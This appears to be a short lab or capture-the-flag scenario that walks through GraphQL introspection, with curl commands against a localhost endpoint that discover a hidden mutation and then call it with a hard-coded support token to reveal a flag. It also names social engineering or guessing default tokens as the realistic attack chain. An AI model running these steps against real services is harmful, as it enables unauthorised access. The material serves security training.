# Scenario 138 — GraphQL introspection

```bash
# 1) Discover the hidden mutation
curl -H content-type:application/json -d '{"query":"{__schema{mutationType{fields{name args{name type{name}} description}}}}"}' \
  http://localhost:8138/graphql

# 2) Read the description — supportToken is "support-2024" (hard-coded for the lab)
curl -H content-type:application/json \
  -d '{"query":"mutation{revealFlag(supportToken:\"support-2024\")}"}' \
  http://localhost:8138/graphql
```
The realistic exploitation chain is: introspection -> discover hidden field, social-engineer or test default values for the supportToken (the lab pins a known string).
